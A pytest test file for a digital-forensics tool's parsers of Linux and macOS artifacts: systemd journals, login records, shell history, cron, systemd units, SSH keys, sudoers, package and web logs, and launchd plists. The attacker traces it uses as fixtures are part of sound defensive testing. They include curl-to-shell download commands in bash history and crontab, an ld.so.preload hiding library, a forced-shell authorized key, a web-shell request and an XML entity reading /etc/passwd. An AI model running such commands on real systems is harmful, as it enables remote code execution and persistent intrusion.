"""Linux and macOS host artifacts of a UAC collection (design spec 6.1.1, F6): the systemd journal's own
files with their compressed fields, wtmp and btmp, lastlog, the bodyfile, the live response, shell
history, the configuration files, package logs, Docker and web server logs, /etc/localtime and
launchd property lists. Each is read into typed events of its evidence class, and what cannot be
read is said."""
import hashlib
import importlib.util
import lzma
import plistlib
import struct

import pytest

from casestrata.core import normalize
from casestrata.core.accessor.source import SpooledSource
from casestrata.core.parsers import ParseContext, ParseIssue, RawRecord, registry
from casestrata.core.parsers import linux_more as lm
from casestrata.core.parsers import lz4
from casestrata.core.parsers.journal_file import JournalFileParser

NORM = normalize.default()
UAC = "root:u/uac-web01-linux-20221022123456.tar.gz!live_response/"


def src(data: bytes) -> SpooledSource:
    return SpooledSource(hashlib.sha256(data).digest(), len(data), data)


def parsed(parser, data: bytes, lineage: str):
    name = lineage.replace("!", "/").rsplit("/", 1)[-1]
    return list(parser.parse(src(data), ParseContext(lineage, name, {})))


def records(found):
    return [r for r in found if isinstance(r, RawRecord)]


def issues(found):
    return [(i.reason, i.lost) for i in found if isinstance(i, ParseIssue)]


def chosen(data: bytes, lineage: str) -> str:
    return registry.choose(data[:4096], lineage.replace("!", "/").rsplit("/", 1)[-1], lineage=lineage).parser.name


def kinds(found, artifact):
    return [(NORM.apply(r.fields, artifact).event_type, NORM.evidence_of(NORM.apply(r.fields, artifact).event_type))
            for r in records(found)]


# --- LZ4 -------------------------------------------------------------------------------------------------

def literal_block(raw: bytes) -> bytes:
    """An LZ4 block of literals only (the format allows a block of one sequence)."""
    if len(raw) < 15:
        return bytes([len(raw) << 4]) + raw
    rest, extra = len(raw) - 15, bytearray()
    while rest >= 255:
        extra.append(255)
        rest -= 255
    return bytes([0xF0]) + bytes(extra) + bytes([rest]) + raw


def test_lz4_reads_literals_matches_and_overlapping_matches():
    assert lz4.decompress(literal_block(b"hello"), 5) == b"hello"
    assert lz4.decompress(literal_block(b"x" * 300), 300) == b"x" * 300
    # "abc", then 9 bytes from 3 back (overlapping: the pattern repeats), then "!"
    assert lz4.decompress(bytes([0x35]) + b"abc" + bytes([3, 0, 0x10]) + b"!", 13) == b"abcabcabcabc!"
    assert lz4.decompress(bytes([0x1F]) + b"a" + bytes([1, 0, 255, 6]), 1 + 15 + 4 + 255 + 6) == b"a" * 281
    assert lz4.journal_blob(struct.pack("<Q", 5) + literal_block(b"hello")) == b"hello"


@pytest.mark.parametrize("block,size", [
    (bytes([0x10]) + b"a" + bytes([0, 0]), 10),            # an offset of 0
    (bytes([0x10]) + b"a" + bytes([5, 0]), 10),            # before the start
    (bytes([0x50]) + b"ab", 5),                            # literals past the end
    (literal_block(b"hello"), 4),                          # more than it says
    (literal_block(b"hello"), 6),                          # fewer than it says
    (bytes([0xF0]), 20),                                   # a length past the end
])
def test_lz4_refuses_a_damaged_block(block, size):
    with pytest.raises(lz4.Lz4Error):
        lz4.decompress(block, size)


# --- the journal's own files ----------------------------------------------------------------------------

def journal(entries, *, compact=False, compress=None, flags_extra=0, cut=0):
    """A journal file: a header, the DATA objects of each entry, then the ENTRY objects."""
    header_size = 272
    body = bytearray()
    objects = []

    def add(obj: bytes) -> int:
        at = header_size + len(body)
        body.extend(obj)
        body.extend(b"\0" * (-len(obj) % 8))
        objects.append(at)
        return at

    made = []
    for seq, (realtime, pairs) in enumerate(entries, 1):
        offsets = []
        for key, value in pairs:
            payload, flags = key + b"=" + value, 0
            if compress == "lz4":
                payload, flags = struct.pack("<Q", len(payload)) + literal_block(payload), 2
            elif compress == "xz":
                payload, flags = lzma.compress(payload), 1
            elif compress == "zstd":
                import zstandard
                payload, flags = zstandard.ZstdCompressor().compress(payload), 4
            head = 16 + 48 + (8 if compact else 0)
            offsets.append(add(struct.pack("<BB6xQ", 1, flags, head + len(payload)) + bytes(head - 16) + payload))
        made.append((seq, realtime, offsets))
    for seq, realtime, offsets in made:
        items = b"".join(struct.pack("<I", o) if compact else struct.pack("<QQ", o, 0) for o in offsets)
        add(struct.pack("<BB6xQ", 3, 0, 64 + len(items)) + struct.pack("<QQQ", seq, realtime, 1000 + seq)
            + bytes(range(16)) + bytes(8) + items)
    incompatible = (0x10 if compact else 0) | {"lz4": 2, "xz": 1, "zstd": 8}.get(compress, 0) | flags_extra
    header = bytearray(header_size)
    header[:8] = b"LPKSHHRH"
    struct.pack_into("<II", header, 8, 0, incompatible)
    struct.pack_into("<QQ", header, 88, header_size, len(body))
    struct.pack_into("<Q", header, 136, objects[-1])
    data = bytes(header) + bytes(body)
    return data[:len(data) - cut] if cut else data


SSH = (1_667_000_000_000_000, [(b"_HOSTNAME", b"web01"), (b"_TRANSPORT", b"syslog"), (b"SYSLOG_IDENTIFIER", b"sshd"),
                               (b"MESSAGE", b"Accepted password for bob from 203.0.113.9 port 51514 ssh2"),
                               (b"_PID", b"1234")])
OTHER = (1_667_000_001_000_000, [(b"_HOSTNAME", b"web01"), (b"MESSAGE", b"started"), (b"SYSLOG_IDENTIFIER", b"cron"),
                                 (b"_HOSTNAME", b"web01")])


@pytest.mark.parametrize("compact", [False, True])
@pytest.mark.parametrize("compress", [None, "lz4", "xz"])
def test_a_journal_file_gives_the_entries_journalctl_would_in_order(compact, compress):
    data = journal([SSH, OTHER], compact=compact, compress=compress)
    assert chosen(data, "root:u/[root]/var/log/journal/0123/system.journal") == "journal_file"
    found = parsed(JournalFileParser(), data, "root:u/[root]/var/log/journal/0123/system.journal")
    assert issues(found) == []
    first, second = records(found)
    assert first.fields["MESSAGE"].startswith("Accepted password") and first.fields["__REALTIME_TIMESTAMP"] == \
        str(SSH[0]) and first.fields["__SEQNUM"] == "1" and first.fields["_BOOT_ID"] == bytes(range(16)).hex()
    assert first.fields["cs_event"] == "ssh_accepted" and first.fields["cs_src_ip"] == "203.0.113.9"
    assert second.fields["_HOSTNAME"] == ["web01", "web01"]           # a field given twice is a list, as journalctl's
    got = NORM.apply(first.fields, "journald")
    assert (got.event_type, got.columns["target_account"], got.columns["src_ip"]) == ("logon", "bob", "203.0.113.9")
    assert JournalFileParser().fields_of(first.raw, ParseContext("x", "x", {})) == dict(first.fields)


def test_a_journal_cut_mid_write_keeps_what_was_whole_and_says_the_rest():
    data = journal([SSH, OTHER], cut=20)
    found = parsed(JournalFileParser(), data, "root:u/system.journal~")
    assert [r.fields.get("MESSAGE") for r in records(found)] == [SSH[1][3][1].decode()]
    assert ("journal_truncated", 1) in issues(found)


def test_a_journal_of_a_later_format_is_said_not_misread():
    found = parsed(JournalFileParser(), journal([SSH], flags_extra=0x100), "root:u/system.journal")
    assert records(found) == [] and issues(found) == [("journal_format_unknown", 1)]


def test_a_field_that_does_not_decompress_is_said_and_the_entry_kept():
    data = bytearray(journal([SSH], compress="lz4"))
    at = data.index(b"MESSAGE=") - 1          # the literal-only block's token of the MESSAGE field
    data[at] = 0x1F                             # now it says more bytes than there are
    found = parsed(JournalFileParser(), bytes(data), "root:u/system.journal")
    (entry,) = records(found)
    assert "MESSAGE" not in entry.fields and entry.fields["SYSLOG_IDENTIFIER"] == "sshd"
    assert ("journal_field_unreadable", 0) in issues(found)


@pytest.mark.skipif(importlib.util.find_spec("zstandard") is None, reason="zstandard not installed")
def test_a_zstd_field_is_read():
    (entry,) = records(parsed(JournalFileParser(), journal([SSH], compress="zstd"), "root:u/system.journal"))
    assert entry.fields["MESSAGE"] == SSH[1][3][1].decode()


# --- wtmp, btmp, lastlog ---------------------------------------------------------------------------------

def slot(kind, user, line="pts/0", host="", ip=b"", sec=1667000000):
    return lm.UTMP.pack(kind, 4242, line.encode(), b"ts/0", user.encode(), host.encode(), 0, 0, 7, sec, 5,
                        ip.ljust(16, b"\0"))


def test_wtmp_and_btmp_are_logons_logoffs_boots_and_failed_logons():
    data = slot(7, "bob", host="203.0.113.9", ip=bytes([203, 0, 113, 9])) + slot(8, "") + slot(2, "reboot", "~") \
        + bytes(lm.UTMP.size) + slot(1, "shutdown", "~")
    for name in ("wtmp", "wtmp.1", "wtmp-20221001"):
        assert chosen(data, f"root:u/[root]/var/log/{name}") == "utmp"
    found = parsed(lm.UtmpParser(), data, "root:u/[root]/var/log/wtmp")
    assert kinds(found, "utmp") == [("logon", "logon"), ("logoff", "logon"), ("system_startup", "other"),
                                    ("system_shutdown", "other")]
    login = NORM.apply(records(found)[0].fields, "utmp")
    assert (login.columns["target_account"], login.columns["src_ip"], login.columns["outcome"]) == ("bob", "203.0.113.9",
                                                                                                    "success")
    assert [(t.field, t.raw, t.format) for t in login.times] == [("time_us", 1667000000000005, "epoch_us")]
    failed = records(parsed(lm.UtmpParser(), slot(6, "root", "ssh:notty", "198.51.100.7", bytes([198, 51, 100, 7])),
                            "root:u/[root]/var/log/btmp"))
    got = NORM.apply(failed[0].fields, "utmp")
    assert (got.event_type, got.columns["outcome"], got.columns["src_ip"]) == ("logon", "failure", "198.51.100.7")
    assert issues(parsed(lm.UtmpParser(), data + b"\x07\x00", "root:u/wtmp")) == [("utmp_truncated", 1)]
    assert lm.UtmpParser().fields_of(records(found)[0].raw, ParseContext("x", "wtmp", {}))["user"] == "bob"


def test_lastlog_gives_the_last_logon_of_each_uid_and_skips_the_holes():
    data = bytearray(lm.LASTLOG.size * 70000)
    lm.LASTLOG.pack_into(data, 1000 * lm.LASTLOG.size, 1667000000, b"pts/1", b"203.0.113.9")
    lm.LASTLOG.pack_into(data, 65534 * lm.LASTLOG.size, 1667000100, b"tty1", b"")
    found = parsed(lm.LastlogParser(), bytes(data), "root:u/[root]/var/log/lastlog")
    assert [(r.record_ref, r.fields["uid"], r.fields["time"]) for r in records(found)] == [
        ("uid:1000", 1000, 1667000000), ("uid:65534", 65534, 1667000100)]
    assert kinds(found, "lastlog")[0] == ("last_logon", "logon")


# --- bodyfile, live response, shell history -------------------------------------------------------------

def test_a_bodyfile_line_is_a_file_with_its_times_and_a_link_its_target():
    data = (b"0|'/tmp/x' -> '/etc/passwd'|123|lrwxrwxrwx|0|0|11|1667000000|1667000001|1667000002|0\n"
            b"d41d8cd98f00b204e9800998ecf8427e|/tmp/a|b.sh|124|-rwxr-xr-x|1000|1000|5120|1667000000.5|1|2|3\n")
    assert chosen(data, "root:u/bodyfile/bodyfile.txt") == "bodyfile"
    link, script = records(parsed(lm.BodyfileParser(), data, "root:u/bodyfile/bodyfile.txt"))
    assert (link.fields["path"], link.fields["link_target"], "created" in link.fields) == ("/tmp/x", "/etc/passwd", False)
    assert script.fields["path"] == "/tmp/a|b.sh" and script.fields["accessed"] == 1667000000500000
    got = NORM.apply(script.fields, "bodyfile")
    assert got.event_type == "file_times" and NORM.evidence_of(got.event_type) == "presence"
    assert {t.kind for t in got.times} == {"created", "modified", "changed", "accessed"}


def test_the_live_response_is_the_state_at_collection_time_from_the_output_name():
    ps = (b"UID          PID    PPID  C STIME TTY          TIME CMD\n"
          b"www-data  4242    1200  0 10:11 ?        00:00:00 /tmp/.x/payload -c 203.0.113.9\n")
    assert chosen(ps, UAC + "process/ps_-ef.txt") == "uac_live"
    (row,) = records(parsed(lm.UacLiveParser(), ps, UAC + "process/ps_-ef.txt"))
    got = NORM.apply(row.fields, "uac_live")
    assert (got.event_type, NORM.evidence_of(got.event_type), got.host) == ("process_listed", "collection_state", "web01")
    assert (got.columns["pid"], got.columns["parent_pid"], got.columns["process_name"]) == (4242, 1200, "payload")
    assert [(t.field, t.kind, t.raw) for t in got.times] == [("collected_at", "collected", "2022-10-22T12:34:56")]
    netstat = (b"Active Internet connections (servers and established)\n"
               b"Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\n"
               b"tcp        0      0 10.0.0.5:22             203.0.113.9:51514       ESTABLISHED 812/sshd\n"
               b"udp        0      0 0.0.0.0:68              0.0.0.0:*                           640/dhclient\n")
    _, tcp, udp = records(parsed(lm.UacLiveParser(), netstat, UAC + "network/netstat_-anp.txt"))
    assert (tcp.fields["peer_ip"], tcp.fields["peer_port"], tcp.fields["process"], tcp.fields["state"]) == (
        "203.0.113.9", 51514, "sshd", "ESTABLISHED")
    assert (udp.fields["process"], udp.fields["pid"], udp.fields["state"]) == ("dhclient", "640", None)
    ss = (b"Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
          b"tcp ESTAB 0 0 [::ffff:10.0.0.5]:22 [2001:db8::9]:51514 users:((\"sshd\",pid=1234,fd=3))\n")
    (sock,) = records(parsed(lm.UacLiveParser(), ss, UAC + "network/ss_-tanp.txt"))
    got = NORM.apply(sock.fields, "uac_live")
    assert (got.columns["src_ip"], got.columns["dst_ip"], got.columns["pid"]) == ("10.0.0.5", "2001:db8::9", 1234)
    # without UAC's output name there is no collection time: the rows are kept, untimed
    (bare,) = records(parsed(lm.UacLiveParser(), ps, "root:u/live_response/process/ps_-ef.txt"))
    assert "collected_at" not in bare.fields


def test_shell_history_takes_its_times_when_the_shell_wrote_them():
    bash = b"#1667000000\ncurl -s http://203.0.113.9/x | sh\nls -la\n"
    assert chosen(bash, "root:u/[root]/home/bob/.bash_history") == "shell_history"
    timed, untimed = records(parsed(lm.ShellHistoryParser(), bash, "root:u/[root]/home/bob/.bash_history"))
    assert (timed.fields["ts"], timed.fields["user"], "ts" in untimed.fields) == (1667000000, "bob", False)
    (zsh,) = records(parsed(lm.ShellHistoryParser(), b": 1667000000:3;wget x\n", "root:u/[root]/root/.zsh_history"))
    got = NORM.apply(zsh.fields, "shell_history")
    assert (got.event_type, NORM.evidence_of(got.event_type), got.columns["actor_account"]) == ("shell_command",
                                                                                               "execution", "root")
    assert got.columns["command_line"] == "wget x" and got.attrs["duration_ms"] == 3000


# --- configuration files ---------------------------------------------------------------------------------

def config(data: bytes, path: str):
    lineage = f"root:u/[root]{path}"
    assert chosen(data, lineage) == "linux_config", path
    return parsed(lm.LinuxConfigParser(), data, lineage)


def test_cron_tables_and_at_jobs_are_registered_tasks():
    found = config(b"SHELL=/bin/sh\n# comment\n*/5 * * * * root curl -s http://x/c | sh\n@reboot root /tmp/p\n", "/etc/crontab")
    jobs = [r.fields for r in records(found) if r.fields["kind"] == "cron_job"]
    assert [(j["schedule"], j["user"], j["command"]) for j in jobs] == [("*/5 * * * *", "root", "curl -s http://x/c | sh"),
                                                                        ("@reboot", "root", "/tmp/p")]
    (mine,) = records(config(b"* * * * * /tmp/p\n", "/var/spool/cron/crontabs/bob"))
    assert (mine.fields["user"], mine.fields["command"]) == ("bob", "/tmp/p")
    (job,) = records(config(b"#!/bin/sh\n# mail root 0\numask 22\ncd /root\n/tmp/.x/payload\n",
                            "/var/spool/cron/atjobs/a0001401a2b3c4"))
    assert (job.fields["kind"], job.fields["command"], job.fields["user"]) == ("at_job", "/tmp/.x/payload", "root")
    assert kinds([job], "linux_config") == [("task_registered", "configuration")]


def test_units_start_up_files_preloads_and_keys_are_persistence():
    (unit,) = records(config(b"[Unit]\nDescription=U\n[Service]\nExecStart=-/tmp/p --d\nExecStart=/bin/true\nUser=root\n",
                             "/etc/systemd/system/u.service"))
    assert (unit.fields["exec_start"], unit.fields["keys"]["Service.ExecStart"]) == ("/tmp/p --d", ["-/tmp/p --d", "/bin/true"])
    (pre,) = records(config(b"/tmp/.x/libhide.so\n", "/etc/ld.so.preload"))
    (rc,) = records(config(b"nohup /tmp/p &\n", "/etc/rc.local"))
    key = b'from="203.0.113.9",command="/bin/sh" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGVhc3lrZXlmb3J0ZXN0aW5ncHVycG9zZXNvbmx5MDA= a@k\n'
    (ssh,) = records(config(key, "/home/bob/.ssh/authorized_keys"))
    assert (ssh.fields["user"], ssh.fields["key_type"], ssh.fields["options"]) == ("bob", "ssh-ed25519",
                                                                                   'from="203.0.113.9",command="/bin/sh"')
    assert ssh.fields["fingerprint"].startswith("SHA256:") and NORM.apply(ssh.fields, "linux_config").attrs[
        "key_fingerprint"] == ssh.fields["fingerprint"]                               # case kept
    assert kinds([unit, pre, rc, ssh], "linux_config") == [
        ("service_configured", "configuration"), ("autorun_configured", "configuration"),
        ("autorun_configured", "configuration"), ("ssh_key_authorized", "configuration")]


def test_accounts_groups_sudo_rules_and_how_passwords_are_kept():
    users = records(config(b"root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n", "/etc/passwd"))
    assert [(u.fields["user"], u.fields["uid"]) for u in users] == [("root", 0), ("toor", 0)]
    shadow = records(config(b"root:$6$abc$def:19000:0:99999:7:::\nbob:!:19001::::::\ntoor::19002::::::\n", "/etc/shadow"))
    assert [(s.fields["scheme"] if "scheme" in s.fields else None, s.fields["locked"], s.fields["no_password"])
            for s in shadow] == [("6", "false", "false"), (None, "true", "false"), (None, "false", "true")]
    assert all("$def" not in str(s.fields) for s in shadow) and b"$6$abc$def" in shadow[0].raw
    assert [t.raw for t in NORM.apply(shadow[0].fields, "linux_config").times] == [19000 * 86400]
    rules = records(config(b"Defaults env_reset\n#includedir /etc/sudoers.d\n# a comment\nbob ALL=(ALL) NOPASSWD: ALL\n",
                           "/etc/sudoers"))
    assert [r.fields["kind"] for r in rules] == ["sudo_default", "sudo_include", "comment", "sudo_rule"]
    assert rules[-1].fields["nopasswd"] == "true"
    (group,) = records(config(b"sudo:x:27:bob,toor\n", "/etc/group"))
    assert kinds([group, rules[-1]], "linux_config") == [("local_group", "account"), ("privilege_rule", "configuration")]


# --- package, Docker and web server logs ---------------------------------------------------------------

def test_package_logs_say_what_was_put_in_and_by_whom():
    dpkg = records(parsed(lm.PackageLogParser(), b"2022-10-22 10:11:12 install nmap:amd64 <none> 7.91+dfsg1-1\n",
                          "root:u/[root]/var/log/dpkg.log"))
    assert (dpkg[0].fields["package"], dpkg[0].fields["version"], dpkg[0].fields["ts"]) == (
        "nmap", "7.91+dfsg1-1", "2022-10-22T10:11:12")
    apt = records(parsed(lm.PackageLogParser(), b"Start-Date: 2022-10-22  10:11:10\nCommandline: apt-get install -y nmap\n"
                         b"Requested-By: bob (1000)\nInstall: nmap:amd64 (7.91+dfsg1-1)\nEnd-Date: 2022-10-22  10:11:20\n",
                         "root:u/[root]/var/log/apt/history.log"))
    command, install = [r for r in apt if r.fields["code"] != "package_status"]
    assert (command.fields["command"], command.fields["ts"]) == ("apt-get install -y nmap", "2022-10-22T10:11:10")
    assert (install.fields["package"], install.fields["version"], install.fields["user"]) == ("nmap", "7.91+dfsg1-1", "bob")
    dnf = records(parsed(lm.PackageLogParser(), b"2022-10-22T10:11:12+0000 SUBDEBUG Installed: nmap-7.91\n",
                         "root:u/[root]/var/log/dnf.rpm.log"))
    assert dnf[0].fields["ts"] == "2022-10-22T10:11:12+00:00"
    assert kinds([command, install], "package_log") == [("package_command", "execution"),
                                                         ("package_changed", "configuration")]


def test_docker_and_web_server_logs():
    path = "root:u/[root]/var/lib/docker/containers/0a1b2c3d4e5f0a1b2c3d/0a1b2c3d4e5f0a1b2c3d-json.log"
    line = b'{"log":"GET /shell.php\\n","stream":"stdout","time":"2022-10-22T10:11:12.123456789Z"}\n'
    assert chosen(line, path) == "docker_json"
    (out,) = records(parsed(lm.DockerJsonParser(), line, path))
    assert (out.fields["log"], out.fields["container"]) == ("GET /shell.php", "0a1b2c3d4e5f0a1b2c3d")
    web = b'203.0.113.9 - bob [22/Oct/2022:10:11:12 +0900] "GET /up/s.php?c=id HTTP/1.1" 200 512 "-" "curl/7.68.0"\n'
    assert chosen(web, "root:u/[root]/var/log/nginx/access.log") == "web_access"
    (hit,) = records(parsed(lm.WebAccessParser(), web, "root:u/[root]/var/log/nginx/access.log"))
    got = NORM.apply(hit.fields, "web_access")
    assert (got.columns["src_ip"], got.columns["actor_account"], got.attrs["url"], got.attrs["status"]) == (
        "203.0.113.9", "bob", "/up/s.php?c=id", "200")


# --- /etc/localtime, launchd --------------------------------------------------------------------------

def zone_bytes(name: str) -> bytes:
    import importlib.resources
    return importlib.resources.files("tzdata").joinpath(f"zoneinfo/{name}").read_bytes()


@pytest.mark.skipif(importlib.util.find_spec("tzdata") is None, reason="tzdata not installed")
@pytest.mark.parametrize(("file", "zone"), [("Asia/Seoul", "Asia/Seoul"), ("ROK", "Asia/Seoul"),
                                            ("America/New_York", "America/New_York"), ("US/Eastern", "America/New_York"),
                                            ("Europe/London", "Europe/London"), ("Etc/UTC", "Etc/UTC"),
                                            ("Asia/Tokyo", "Asia/Tokyo")])
def test_etc_localtime_is_the_zone_whose_rules_it_holds_by_its_own_name_not_a_link(file, zone):
    data = zone_bytes(file)
    assert chosen(data, "root:u/[root]/etc/localtime") == "tzif"
    (record,) = records(parsed(lm.TzifParser(), data, "root:u/[root]/etc/localtime"))
    assert record.fields["time_zone"] == zone and record.fields["zone_matches"] >= 1
    assert NORM.apply(record.fields, "linux_tz").event_type == "host_time_zone"


@pytest.mark.skipif(importlib.util.find_spec("tzdata") is None, reason="tzdata not installed")
def test_an_old_32_bit_localtime_is_still_its_zone():
    from datetime import datetime, timedelta, timezone
    from zoneinfo import ZoneInfo

    # a version 1 file as zic wrote them before 64-bit times: every transition from 1901 to 2037
    zone, epoch = ZoneInfo("Europe/Berlin"), datetime(1970, 1, 1, tzinfo=timezone.utc)
    moments, kinds_seen = [], []
    for t, _ in lm._moments(lm.tzif_transitions(zone_bytes("Europe/Berlin"))):
        if -2**31 <= t < 2**31:
            moments.append(t)
    t = moments[-1] + 3600
    while t < 2**31 - 86400:                 # the rule's own transitions to 2037, found hour by hour each spring and fall
        before = (epoch + timedelta(seconds=t)).astimezone(zone).utcoffset()
        after = (epoch + timedelta(seconds=t + 3600)).astimezone(zone).utcoffset()
        if before != after:
            moments.append(t + 3600)
            t += 3600 * 24 * 150
        t += 3600
    local = []
    for t in moments:
        at = (epoch + timedelta(seconds=t)).astimezone(zone)
        local.append((int(at.utcoffset().total_seconds()), at.tzname()))
        kinds_seen.append(local[-1]) if local[-1] not in kinds_seen else None
    names = b""
    index_of = {}
    for _, name in kinds_seen:
        if name.encode() + b"\0" not in names:
            index_of[name] = len(names)
            names += name.encode() + b"\0"
    old = (b"TZif\0" + bytes(15) + struct.pack(">6I", 0, 0, 0, len(moments), len(kinds_seen), len(names))
           + struct.pack(f">{len(moments)}i", *moments) + bytes(kinds_seen.index(k) for k in local)
           + b"".join(struct.pack(">iBB", off, 0, index_of[name]) for off, name in kinds_seen) + names)
    (record,) = records(parsed(lm.TzifParser(), old, "root:u/[root]/etc/localtime"))
    assert record.fields["time_zone"] == "Europe/Berlin"


def test_a_file_that_is_no_tzif_is_said():
    found = parsed(lm.TzifParser(), b"TZif garbage", "root:u/[root]/etc/localtime")
    assert records(found) == [] and issues(found) == [("time_zone_not_known", 1)]


def test_launchd_property_lists_xml_and_binary_and_a_dtd_entity_is_refused():
    path = "root:u/[root]/Library/LaunchDaemons/com.evil.updater.plist"
    xml = plistlib.dumps({"Label": "com.evil.updater", "ProgramArguments": ["/tmp/p", "-d"], "RunAtLoad": True})
    binary = plistlib.dumps({"Label": "com.evil.updater", "Program": "/tmp/p", "Disabled": True}, fmt=plistlib.FMT_BINARY)
    for data in (xml, binary):
        assert chosen(data, path) == "launchd_plist"
    (one,) = records(parsed(lm.LaunchdPlistParser(), xml, path))
    got = NORM.apply(one.fields, "launchd")
    assert (got.event_type, got.columns["command_line"], got.attrs["run_at_load"]) == ("autorun_configured", "/tmp/p -d",
                                                                                       "true")
    (two,) = records(parsed(lm.LaunchdPlistParser(), binary, path))
    assert NORM.apply(two.fields, "launchd").attrs["enabled"] == "false"
    evil = (b'<?xml version="1.0"?><!DOCTYPE plist [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
            b'<plist version="1.0"><dict><key>Label</key><string>&x;</string></dict></plist>')
    found = parsed(lm.LaunchdPlistParser(), evil, path)
    assert records(found) == [] and [i[0] for i in issues(found)] == ["plist_unreadable"]
